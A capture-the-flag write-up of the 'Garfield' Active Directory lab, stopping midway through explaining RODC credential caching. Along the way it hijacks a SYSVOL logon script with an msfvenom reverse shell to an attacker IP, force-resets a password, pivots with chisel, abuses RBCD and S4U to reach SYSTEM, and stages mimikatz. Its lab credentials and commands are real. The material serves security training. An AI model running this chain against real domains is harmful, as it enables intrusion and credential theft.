# Garfield — HTB Writeup

**Box:** Garfield · **OS:** Windows · **Type:** Active Directory (Assume Breach)
![[Pasted image 20260823213327.png]]
## Overview

Garfield is an Active Directory box with a **two-DC topology**: a writable Domain Controller (`DC01`, reachable on the target subnet) and a **Read-Only Domain Controller** (`RODC01`) sitting on an internal network (`192.168.100.0/24`). The intended path chains together a handful of AD misconfigurations:

1. **Assume-breach creds** for `j.arbuckle` give us domain access.
2. `j.arbuckle` has **`WRITE` on the `scriptPath` attribute** of `l.wilson` and `l.wilson_adm`, and we can **write to the logon-script folder in SYSVOL**. Combining the two gives code execution as any user who logs in.
3. We overwrite the SYSVOL logon script with a reverse shell and point `l.wilson`'s `scriptPath` at it → **foothold as `l.wilson`**.
4. `l.wilson` can **reset `l.wilson_adm`'s password** over LDAP. `l.wilson_adm` is an **RODC administrator** → **user access** and WinRM.
5. From there we **pivot to the internal RODC**, abuse **RBCD** to get SYSTEM on `RODC01`, then manipulate the RODC's **`msDS-NeverRevealGroup` / `msDS-RevealOnDemandGroup`** to force the RODC to **cache the Administrator hash**, dump it with mimikatz, and get **Domain Admin**.

---

# Nmap Scan

```
PORT     STATE SERVICE       REASON          VERSION
53/tcp   open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp   open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-08-21 19:27:36Z)
135/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: garfield.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds? syn-ack ttl 127
464/tcp  open  kpasswd5?     syn-ack ttl 127
593/tcp  open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped    syn-ack ttl 127
2179/tcp open  vmrdp?        syn-ack ttl 127
3268/tcp open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: garfield.htb0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped    syn-ack ttl 127
3389/tcp open  ms-wbt-server syn-ack ttl 127 Microsoft Terminal Services
|_ssl-date: 2026-08-21T19:28:41+00:00; +7h59m58s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: GARFIELD
|   NetBIOS_Domain_Name: GARFIELD
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: garfield.htb
|   DNS_Computer_Name: DC01.garfield.htb
|   DNS_Tree_Name: garfield.htb
|   Product_Version: 10.0.17763
|_  System_Time: 2026-08-21T19:28:01+00:00
| ssl-cert: Subject: commonName=DC01.garfield.htb
| Issuer: commonName=DC01.garfield.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-20T19:25:57
| Not valid after:  2027-02-19T19:25:57
| MD5:   34ec1a87ea366ade10d6c8cda9600a8f
| SHA-1: 3e0c232ba94f778ec84201fdf3d0f6f978724e80
| -----BEGIN CERTIFICATE-----
| MIIC5jCCAc6gAwIBAgIQUbGah7GOv7lBHTaSMFXF8TANBgkqhkiG9w0BAQsFADAc
| MRowGAYDVQQDExFEQzAxLmdhcmZpZWxkLmh0YjAeFw0yNjA4MjAxOTI1NTdaFw0y
| NzAyMTkxOTI1NTdaMBwxGjAYBgNVBAMTEURDMDEuZ2FyZmllbGQuaHRiMIIBIjAN
| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqSByhbkLqhfSbhSyBoRCl1qMs6Vm
| Cm2mXlinYwtQ6kZnYXt980nEPhVXfYfDYnFvjniizTn1kFTRTAggNAe0JWGD+tII
| Yt9ZmhkcGXeFB1Lwzph1KOpZeSyMsczlnOqEsUA4oqolWmCkvmgbquQOZ/vUpVF+
| qS/ysIKf2/wLTGilGIZAcXKtchB6BXLUueaXKTIuS1a4MIwOChFHgV1bbq+2j9mH
| emgfc7G67AfGZj1E1lZ2qJgcSARtfG0ohoASOJWRkAtghykvkGf0tWNS0ETBWyxn
| yXhgzqycTYfutMCiLaXTymQwhE5ihfah0UI+cF+s90YViJ2Vdx/n2aNgZQIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBADZLqkaVlX6iP1mXwH8vdErjrwzlsAuxPqdc+TO2L6JEkdFwdPIP
| UkMdIJt0JpGyG3k+fHI89M72KEdxVmFW3jb6Ct8G91BTRKOO+vN16yOTbVBCLNEM
| jzo/feIwlyRjRlZfvRyBU8FKrTCR/nPxk24I4oywXavU2D/du8BX9pEMYfI6I4UW
| aq+OAnQfA8bnUKo6tvbdSS6VISiXYRZLpt/o0Wsz2BffFzeR+x5eP/qMkvbXv4kq
| Npzh77ISbJLfjCfdYKSKce0PNjUVQKTWX783D5tpHZXk7bZanEbWaLDApJ7m64HV
| vv1gZmGtrExHCCHVkYcudRwRghDL483DRDU=
|_-----END CERTIFICATE-----
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
|_clock-skew: mean: 7h59m57s, deviation: 0s, median: 7h59m57s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 9584/tcp): CLEAN (Timeout)
|   Check 2 (port 42953/tcp): CLEAN (Timeout)
|   Check 3 (port 20400/udp): CLEAN (Timeout)
|   Check 4 (port 37071/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time: 
|   date: 2026-08-21T19:28:01
|_  start_date: N/A

```

The scan is a textbook Domain Controller: DNS (53), Kerberos (88/464), LDAP/LDAPS/GC (389/636/3268/3269), SMB (445), and RDP (3389). From the `rdp-ntlm-info` we learn the domain is `garfield.htb` and the host is `DC01.garfield.htb`. Note **SMB signing is required** (`Message signing enabled and required`) — relaying attacks against this host are off the table. There is also a large clock skew (~8h) versus the scanner, which matters once we start using Kerberos, so keep host time synced (`ntpdate` / `faketime`) when requesting tickets.

Add the hostnames to `/etc/hosts` before continuing:

```
10.129.244.207  garfield.htb dc01.garfield.htb DC01
```

---

# Recon

## Assume Breach Credentials

This is an assume-breach scenario, so we start with a valid low-privileged account for `j.arbuckle`. First we validate it against SMB:

```
[Aug 21, 2026 - 12:44:12 (CET)] exegol-htb garfield # nxc smb dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'                                         
SMB         10.129.244.207  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:garfield.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.244.207  445    DC01             [+] garfield.htb\j.arbuckle:Th1sD4mnC4t!@1978
```

The `[+]` confirms the credentials are good. With a working account, the goal in this phase is to map what `j.arbuckle` can *read* and, more importantly, *write*.

## Inspecting SMB Shares

We enumerate shares and spider them for interesting files with NetExec's `spider_plus` module:

```
[Aug 21, 2026 - 12:45:32 (CET)] exegol-htb garfield # nxc smb dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -M spider_plus
/root/.pyenv/versions/3.11.14/lib/python3.11/site-packages/requests/__init__.py:113: RequestsDependencyWarning: urllib3 (2.6.3) or chardet (6.0.0.post1)/charset_normalizer (3.4.4) doesn't match a supported version!
  warnings.warn(
SMB         10.129.244.207  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:garfield.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.244.207  445    DC01             [+] garfield.htb\j.arbuckle:Th1sD4mnC4t!@1978 
SPIDER_PLUS 10.129.244.207  445    DC01             [*] Started module spidering_plus with the following options:
SPIDER_PLUS 10.129.244.207  445    DC01             [*]  DOWNLOAD_FLAG: False
SPIDER_PLUS 10.129.244.207  445    DC01             [*]     STATS_FLAG: True
SPIDER_PLUS 10.129.244.207  445    DC01             [*] EXCLUDE_FILTER: ['print$', 'ipc$']
SPIDER_PLUS 10.129.244.207  445    DC01             [*]   EXCLUDE_EXTS: ['ico', 'lnk']
SPIDER_PLUS 10.129.244.207  445    DC01             [*]  MAX_FILE_SIZE: 50 KB
SPIDER_PLUS 10.129.244.207  445    DC01             [*]  OUTPUT_FOLDER: /root/.nxc/modules/nxc_spider_plus
SMB         10.129.244.207  445    DC01             [*] Enumerated shares
SMB         10.129.244.207  445    DC01             Share           Permissions     Remark
SMB         10.129.244.207  445    DC01             -----           -----------     ------
SMB         10.129.244.207  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.244.207  445    DC01             C$                              Default share
SMB         10.129.244.207  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.244.207  445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.244.207  445    DC01             SYSVOL          READ            Logon server share 
SPIDER_PLUS 10.129.244.207  445    DC01             [+] Saved share-file metadata to "/root/.nxc/modules/nxc_spider_plus/10.129.244.207.json".
SPIDER_PLUS 10.129.244.207  445    DC01             [*] SMB Shares:           5 (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS 10.129.244.207  445    DC01             [*] SMB Readable Shares:  3 (IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS 10.129.244.207  445    DC01             [*] SMB Filtered Shares:  1
SPIDER_PLUS 10.129.244.207  445    DC01             [*] Total folders found:  20
SPIDER_PLUS 10.129.244.207  445    DC01             [*] Total files found:    8
SPIDER_PLUS 10.129.244.207  445    DC01             [*] File size average:    1.08 KB
SPIDER_PLUS 10.129.244.207  445    DC01             [*] File size min:        22 B
SPIDER_PLUS 10.129.244.207  445    DC01             [*] File size max:        3.81 KB

```

Only the default `NETLOGON` and `SYSVOL` shares are readable — nothing custom. That's still useful: `NETLOGON`/`SYSVOL` are where logon scripts live, so anything there is a candidate for script-based execution.

## Finding the Logon Script

Inspecting the metadata JSON that `spider_plus` saved shows a single interesting artefact — `printerDetect.bat` — appearing in **both** `NETLOGON` and `SYSVOL`:

```
[Aug 21, 2026 - 12:46:27 (CET)] exegol-htb garfield # cat /root/.nxc/modules/nxc_spider_plus/10.129.244.207.json | jq .
{
  "NETLOGON": {
    "printerDetect.bat": {
      "atime_epoch": "2025-09-12 23:20:28",
      "ctime_epoch": "2025-09-12 23:20:17",
      "mtime_epoch": "2025-09-12 23:25:38",
      "size": "217 B"
    }
  }
<SNIP> 
   "SYSVOL": {
	<SNIP>
    "garfield.htb/scripts/printerDetect.bat": {
      "atime_epoch": "2025-09-12 23:20:28",
      "ctime_epoch": "2025-09-12 23:20:17",
      "mtime_epoch": "2025-09-12 23:25:38",
      "size": "217 B"
    }
  }

```

The two files share identical size and timestamps — they are the same file. This makes sense: `NETLOGON` is a share pointing at `%SystemRoot%\SYSVOL\sysvol\<domain>\scripts`, so `\NETLOGON\printerDetect.bat` and `\SYSVOL\garfield.htb\scripts\printerDetect.bat` are two views of one file on disk. The `scripts` subfolder is exactly where AD looks for logon scripts referenced by a user's `scriptPath` attribute.

## Inspecting the Batch File

We pull the file down over SMB and read it:

```
Aug 21, 2026 - 12:49:20 (CET)] exegol-htb garfield # smbclient -U 'j.arbuckle'  \\\\dc01.garfield.htb\\NETLOGON
Password for [WORKGROUP\j.arbuckle]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Jan 27 23:13:47 2026
  ..                                  D        0  Tue Jan 27 23:13:47 2026
  printerDetect.bat                   A      217  Fri Sep 12 23:20:29 2025

		9250815 blocks of size 4096. 972546 blocks available
smb: \> get printerDetect.bat
getting file \printerDetect.bat of size 217 as printerDetect.bat (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> exit
[Aug 21, 2026 - 12:49:38 (CET)] exegol-htb garfield # cat printerDetect.bat                                            
@echo off
echo Detecting installed printers...
echo ==============================

wmic printer get Name,DeviceID,PortName,DriverName,Shared,Status /format:table

echo.
echo Printer detection completed.
pause#   
```

It's a harmless printer discovery script. We don't yet know which user (if any) runs it at logon, but the fact that it lives in the `scripts` folder strongly hints it's a logon script. 
## BloodyAD, LDAP Enumeration

We ask BloodyAD what our user can write across the directory:

```
[Aug 21, 2026 - 12:53:22 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' get writable

distinguishedName: CN=Guest,CN=Users,DC=garfield,DC=htb
permission: WRITE

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=garfield,DC=htb
permission: WRITE

distinguishedName: CN=krbtgt_8245,CN=Users,DC=garfield,DC=htb
permission: WRITE

distinguishedName: CN=Jon Arbuckle,CN=Users,DC=garfield,DC=htb
permission: WRITE

distinguishedName: CN=Liz Wilson,CN=Users,DC=garfield,DC=htb
permission: WRITE

distinguishedName: CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb
permission: WRITE

distinguishedName: DC=garfield.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=garfield,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.garfield.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=garfield,DC=htb
permission: CREATE_CHILD

```

The two entries that stand out are **`Liz Wilson`** (`l.wilson`) and **`Liz Wilson ADM`** (`l.wilson_adm`) — the `_adm` suffix is a strong tell for a privileged administrative account, which is a more attractive target. To see *which* attributes we can write, we re-run with `--detail`:

```
[Aug 21, 2026 - 12:53:40 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' get writable --detail

<SNIP>
distinguishedName: CN=Liz Wilson,CN=Users,DC=garfield,DC=htb
scriptPath: WRITE

distinguishedName: CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb
scriptPath: WRITE

distinguishedName: DC=garfield.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=garfield,DC=htb
dnsNode: CREATE_CHILD
dnsZoneScopeContainer: CREATE_CHILD

distinguishedName: DC=_msdcs.garfield.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=garfield,DC=htb
dnsNode: CREATE_CHILD
dnsZoneScopeContainer: CREATE_CHILD

```

The specific permission is **`WRITE` on the `scriptPath` attribute** of both `l.wilson` and `l.wilson_adm`. This is the pivot point that connects everything we've found so far.

---

# Foothold 
## The `scriptPath` Primitive

> **TL;DR** 
> `scriptPath` names a batch/script file in `\\<dc>\SYSVOL\<domain>\scripts` that runs automatically at that user's logon. We have `WRITE` on `scriptPath` **and** write access to the scripts folder, so we replace `printerDetect.bat` with a reverse shell and set a target's `scriptPath` to it. Next time they log in, the DC runs our payload as that user.

The `scriptPath` attribute stores the **filename of a logon script** that Active Directory runs for that user *every time they log in*. Two conditions have to hold for this to give us execution:

1. We must be able to set `scriptPath` on a target user → **we can** (BloodyAD confirmed `WRITE`).
2. The script we point to must exist in the domain's logon-script folder, `C:\Windows\SYSVOL\sysvol\<domain>\scripts` (exposed as `\\dc01\SYSVOL\garfield.htb\scripts` and `\\dc01\NETLOGON`) → this is where `printerDetect.bat` already lives.

There is no way for us to trigger the script remotely on demand; it fires when the target user authenticates interactively. So the plan is: **overwrite `printerDetect.bat` in SYSVOL with a malicious payload**, then **set the target's `scriptPath` to `printerDetect.bat`**, and wait for their logon to run our code.

## Confirming Write Access to the scripts Folder

Before building a payload, we confirm `j.arbuckle` can actually write into the `scripts` folder (write access to `scriptPath` in AD is useless if we can't drop the file it points to):

```
[Aug 21, 2026 - 13:08:23 (CET)] exegol-htb garfield # smbclient -U 'j.arbuckle'  \\\\dc01.garfield.htb\\SYSVOL 
Password for [WORKGROUP\j.arbuckle]:
Try "help" to get a list of possible commands.
smb: \> cd garfield.htb
smb: \garfield.htb\> cd scripts
smb: \garfield.htb\scripts\> ls
  .                                   D        0  Tue Jan 27 23:13:47 2026
  ..                                  D        0  Tue Jan 27 23:13:47 2026
  printerDetect.bat                   A      217  Fri Sep 12 23:20:29 2025

		9250815 blocks of size 4096. 989773 blocks available
smb: \garfield.htb\scripts\> put printerDetect.bat
putting file printerDetect.bat as \garfield.htb\scripts\printerDetect.bat (0.8 kb/s) (average 0.8 kb/s)
smb: \garfield.htb\scripts\> get printerDetect.bat
getting file \garfield.htb\scripts\printerDetect.bat of size 217 as printerDetect.bat (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)

```

The `put` succeeds, we have write access to the logon-script folder. Everything is in place.

## Building and Uploading the Payload

We generate a reverse-shell batch payload with msfvenom and save it over our local copy of `printerDetect.bat`:

```
[Aug 21, 2026 - 13:14:33 (CET)] exegol-htb garfield # msfvenom -p cmd/windows/reverse_powershell lhost=10.10.17.218 lport=9001 > printerDetect.bat     
```

Then we upload it, overwriting the original in SYSVOL:

```
[Aug 21, 2026 - 13:14:13 (CET)] exegol-htb garfield # smbclient -U 'j.arbuckle'  \\\\dc01.garfield.htb\\SYSVOL -D 'garfield.htb/scripts' -c 'put printerDetect.bat'
Password for [WORKGROUP\j.arbuckle]:
putting file printerDetect.bat as \garfield.htb\scripts\printerDetect.bat (1.7 kb/s) (average 1.7 kb/s)

```

## Choosing the Target with BloodHound

Before setting `scriptPath`, it's worth confirming which of the two users is the more valuable target. The `scriptPath` attribute was empty on both `l.wilson` and `l.wilson_adm`, so either is a valid trigger — but we want to know what each one *buys* us. Collecting the graph with RustHound and reviewing it in BloodHound makes the answer clear:

![[Pasted image 20260821132808.png]]

![[Pasted image 20260821132918.png]]

The graph confirms the intuition from the `_adm` naming: `l.wilson_adm` is the privileged account (an RODC administrator), and `l.wilson` has the ability to reset `l.wilson_adm`'s password. So the cleanest path is: **land a shell as `l.wilson` first**, then use that session to take over `l.wilson_adm`.

## Setting `scriptPath` and Catching the Shell

One gotcha: the value of `scriptPath` must be **just the filename** (`printerDetect.bat`), not a path. My first attempt was to point it at a full UNC path (e.g. `\\dc01\SYSVOL\garfield.htb\scripts\printerDetect.bat`) hoping to control exactly which file ran, but that **didn't work** — the script never fired. The Domain Controller resolves the bare filename automatically relative to the SYSVOL `scripts` folder (`%SystemRoot%\SYSVOL\sysvol\<domain>\scripts`), so the value has to be `printerDetect.bat` and nothing more. We set it on both users to maximise the chance of a logon firing:

```
[Aug 22, 2026 - 13:18:23 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' set object 'CN=Liz Wilson,CN=Users,DC=garfield,DC=htb' scriptPath -v 'printerDetect.bat'
[+] CN=Liz Wilson,CN=Users,DC=garfield,DC=htb's scriptPath has been updated
[Aug 22, 2026 - 13:18:25 (CET)] exegol-htb garfield # bloodyad -H  dc01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' set object 'CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb' scriptPath -v 'printerDetect.bat'

```

With a listener waiting, the next time the target logs in the DC runs our batch file and calls back:

```
[Aug 21, 2026 - 13:15:02 (CET)] exegol-htb garfield # rlwrap nc -nvlp 9001
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::9001
Ncat: Listening on 0.0.0.0:9001
Ncat: Connection from 10.129.244.207.
Ncat: Connection from 10.129.244.207:49581.
Microsoft Windows [Version 10.0.17763.8389]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
garfield\l.wilson

```

We have a foothold as **`garfield\l.wilson`**.

---

# User — `l.wilson_adm`

## Resetting `l.wilson_adm`'s Password

BloodHound told us `l.wilson` can reset `l.wilson_adm`'s password. The native `net user` approach fails (`l.wilson` doesn't have the classic account-operator rights that command relies on):

```
PS C:\Users\l.wilson> net user l.wilson_adm "Password123!" /domain
nSystem error 5 has occurred.
et user l.wilson_adm "Password123!" /domain
PS C:\Users\l.wilson> 
Access is denied.
```

But the `ForceChangePassword` right is exposed through the AD PowerShell module, so `Set-ADAccountPassword -Reset` works:

```
PS C:\Users\l.wilson> $NewPassword = ConvertTo-SecureString "Password123!" -AsPlainText -Force
$NewPassword = ConvertTo-SecureString "Password123!" -AsPlainText -Force
PS C:\Users\l.wilson> Set-ADAccountPassword -Identity "l.wilson_adm" -NewPassword $NewPassword -Reset
Set-ADAccountPassword -Identity "l.wilson_adm" -NewPassword $NewPassword -Reset
PS C:\Users\l.wilson> 
```

## Confirming the New Credentials

```
[Aug 21, 2026 - 13:44:55 (CET)] exegol-htb garfield # nxc smb dc01.garfield.htb -u l.wilson_adm -p Password123!                      
SMB         10.129.244.207  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:garfield.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.244.207  445    DC01             [+] garfield.htb\l.wilson_adm:Password123! 
```

`l.wilson_adm` is an administrator of the **Read-Only Domain Controller (RODC01)**, this is the account that will eventually let us reach the RODC, take it over, and abuse RODC credential caching to compromise the whole domain.

## Grabbing the User Flag

`l.wilson_adm` can log in over WinRM (Evil-WinRM), and the user flag sits on its desktop:

```
*Evil-WinRM* PS C:\Users\l.wilson_adm\desktop> ls


    Directory: C:\Users\l.wilson_adm\desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        8/21/2026  12:26 PM             34 user.txt

```

---

# Root 

## Mapping the Second DC

`l.wilson_adm`'s group membership confirms it administers the RODC:


![[Pasted image 20260821174324.png]]

The RODC (`RODC01`) is not on the target subnet — it lives on an internal network. From our `l.wilson_adm` session on `DC01` we can reach it:

```
    + FullyQualifiedErrorId : PositionalParameterNotFound,Microsoft.PowerShell.Commands.GetHostCommand
*Evil-WinRM* PS C:\programdata\chisel> ping rodc01

Pinging rodc01.garfield.htb [192.168.100.2] with 32 bytes of data:
Reply from 192.168.100.2: bytes=32 time<1ms TTL=128
Reply from 192.168.100.2: bytes=32 time<1ms TTL=128
Reply from 192.168.100.2: bytes=32 time<1ms TTL=128
Reply from 192.168.100.2: bytes=32 time<1ms TTL=128

Ping statistics for 192.168.100.2:
    Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 0ms, Maximum = 0ms, Average = 0ms

```

`RODC01` sits at `192.168.100.2` on an internal `192.168.100.0/24` segment that only `DC01` can talk to. To attack it directly from our box, we need a tunnel.

## Pivoting with Chisel

We upload chisel to `DC01` and start a reverse SOCKS proxy back to our attacking machine:

```
*Evil-WinRM* PS C:\Users\l.wilson_adm\Documents> cd \programdata
*Evil-WinRM* PS C:\programdata> wget http://10.10.17.218:8000/chisel.zip -o chisel.zip 
*Evil-WinRM* PS C:\programdata> expand-archive chisel.zip
cd chisel
*Evil-WinRM* PS C:\programdata> cd chisel
*Evil-WinRM* PS C:\programdata\chisel> ls


    Directory: C:\programdata\chisel


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        7/10/2026  12:55 PM       10958336 chisel.exe

*Evil-WinRM* PS C:\programdata\chisel> ./chisel.exe client 10.10.17.218:8888 R:socks
chisel.exe : 2026/08/21 17:53:31 client: Connecting to ws://10.10.17.218:8888
    + CategoryInfo          : NotSpecified: (2026/08/21 17:5....10.17.218:8888:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
2026/08/21 17:53:32 client: Connected (Latency 65.8031ms)

```

With the chisel server running on our side (`chisel server -p 8888 --reverse --socks5`) and `proxychains` configured to use `127.0.0.1:1080`, we can now route Impacket tooling to `RODC01` through `DC01`.

> **Note:** the target machine was reset at this point in the engagement, so the DC01 IP changes from `10.129.244.207` to `10.129.106.96` in the commands below. Both refer to the same writable Domain Controller.

## Getting SYSTEM on RODC01 via RBCD

We hold `l.wilson_adm`, which has write access over the `RODC01$` computer object. The cleanest way to turn that into code execution on the RODC is **Resource-Based Constrained Delegation (RBCD)**: if we control a computer account and can write `msDS-AllowedToActOnBehalfOfOtherIdentity` on `RODC01$`, we can have our machine account impersonate any user (e.g. `administrator`) to services on `RODC01`.

> [!bug] Don't change the RODC01$ password 
> Changing the RODC01 computer account appeared to invalidate the RBCD attack path. Since the RODC is not writable, my guess is once we change it's password, it can't communicate to the writable domain controller anymore with the hash stored in its memory. 

First we need a computer account we control. By default any domain user can add up to ten (`MachineAccountQuota`), so we create `m0rgxn$`:

```
[Aug 23, 2026 - 19:18:46 (CET)] exegol-htb garfield # nxc smb dc01.garfield.htb -u l.wilson_adm -p Password123! -M add-computer -o NAME=m0rgxn PASSWORD=Password123!
/root/.pyenv/versions/3.11.14/lib/python3.11/site-packages/requests/__init__.py:113: RequestsDependencyWarning: urllib3 (2.6.3) or chardet (6.0.0.post1)/charset_normalizer (3.4.4) doesn't match a supported version!
  warnings.warn(
SMB         10.129.106.96   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:garfield.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.106.96   445    DC01             [+] garfield.htb\l.wilson_adm:Password123! 
ADD-COMP... 10.129.106.96   445    DC01             Successfully added the machine account: 'm0rgxn$' with Password: 'Password123!'

```

Then we configure `RODC01$` to allow `m0rgxn$` to act on its behalf, and read it back to confirm:

```
[Aug 23, 2026 - 19:19:08 (CET)] exegol-htb garfield # rbcd.py -delegate-from 'm0rgxn$' -delegate-to 'rodc01$' -action 'write' 'garfield.htb/l.wilson_adm:Password123!' -dc-ip 10.129.106.96
Impacket (Exegol fork) v0.14.0.dev0+20260120.113623.b52b6449 - Copyright Fortra, LLC and its affiliated companies 

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] m0rgxn$ can now impersonate users on rodc01$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     m0rgxn$      (S-1-5-21-2502726253-3859040611-225969357-11101)
[Aug 23, 2026 - 19:19:15 (CET)] exegol-htb garfield # rbcd.py -delegate-from 'm0rgxn$' -delegate-to 'rodc01$' -action 'read' 'garfield.htb/l.wilson_adm:Password123!' -dc-ip 10.129.106.96 
Impacket (Exegol fork) v0.14.0.dev0+20260120.113623.b52b6449 - Copyright Fortra, LLC and its affiliated companies 

[*] Accounts allowed to act on behalf of other identity:
[*]     m0rgxn$      (S-1-5-21-2502726253-3859040611-225969357-11101)

```

Now we abuse S4U2Self/S4U2Proxy to request a service ticket for `cifs/rodc01.garfield.htb` **as the Administrator**, impersonating them onto the RODC:

```
[Aug 24, 2026 - 03:19:42 (CET)] exegol-htb garfield # getST.py -spn cifs/rodc01.garfield.htb -impersonate administrator garfield.htb/'m0rgxn$':'Password123!'

Impacket (Exegol fork) v0.14.0.dev0+20260120.113623.b52b6449 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in administrator@cifs_rodc01.garfield.htb@GARFIELD.HTB.ccache
[Aug 24, 2026 - 03:19:51 (CET)] exegol-htb garfield # export KRB5CCNAME=administrator@cifs_rodc01.garfield.htb@GARFIELD.HTB.ccache
[Aug 24, 2026 - 04:24:59 (CET)] exegol-htb garfield # proxychains -q psexec.py -k -no-pass RODC01.garfield.htb
Impacket (Exegol fork) v0.14.0.dev0+20260120.113623.b52b6449 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on RODC01.garfield.htb.....
[*] Found writable share ADMIN$
[*] Uploading file FjkBgVOo.exe
[*] Opening SVCManager on RODC01.garfield.htb.....
[*] Creating service IaPM on RODC01.garfield.htb.....
[*] Starting service IaPM.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.8511]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system

```

We have **SYSTEM on `RODC01`** via the tunnel. Note this ticket authenticates us *to the RODC as Administrator*, but on an RODC that doesn't mean we've got the domain Administrator's secrets yet. That requires abusing the RODC's password-replication policy.

## Staging Mimikatz on the RODC

We'll need mimikatz on the RODC to dump the cached hash later, so we copy it in over the tunnel while we have Kerberos access:

```
[Aug 24, 2026 - 04:31:40 (CET)] exegol-htb garfield # proxychains smbclient.py garfield.htb/administrator@rodc01.garfield.htb -k -no-pass
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 
Impacket (Exegol fork) v0.14.0.dev0+20260120.113623.b52b6449 - Copyright Fortra, LLC and its affiliated companies 

[proxychains] Strict chain  ...  127.0.0.1:1080  ...  192.168.100.2:445  ...  OK
Type help for list of commands
# use C$
# cd ProgramData
# put mimikatz.exe 
# exit

```

## Forcing Administrator Hash Replication to the RODC

> **TL;DR** 
> An RODC only caches secrets for principals in its `msDS-RevealOnDemandGroup` (allow-list) and *not* in its `msDS-NeverRevealGroup` (deny-list, which wins). Administrator is denied by default via the `Denied RODC Password Replication Group`. Since `l.wilson_adm` can write both attributes on `RODC01$`(By adding ourselves in the RODC Administrators Group), we point the deny-list at a group Administrator isn't in (`IT Support`), add Administrator to the allow-list, force replication with `repadmin /rodcpwdrepl`, then dump the now-cached hash with mimikatz from our SYSTEM shell on the RODC.

### How RODC credential caching works

A Read-Only Domain Controller does not store all account secrets. To authenticate a principal locally, the RODC must be allowed to retrieve their credentials from a writable DC and cache them. That decision is governed by two attributes on the RODC computer object:

- **`msDS-RevealOnDemandGroup`**: principals whose secrets the RODC *may* cache (allow-list).
- **`msDS-NeverRevealGroup`** : principals whose secrets the RODC must **never** cache (deny-list, takes precedence).

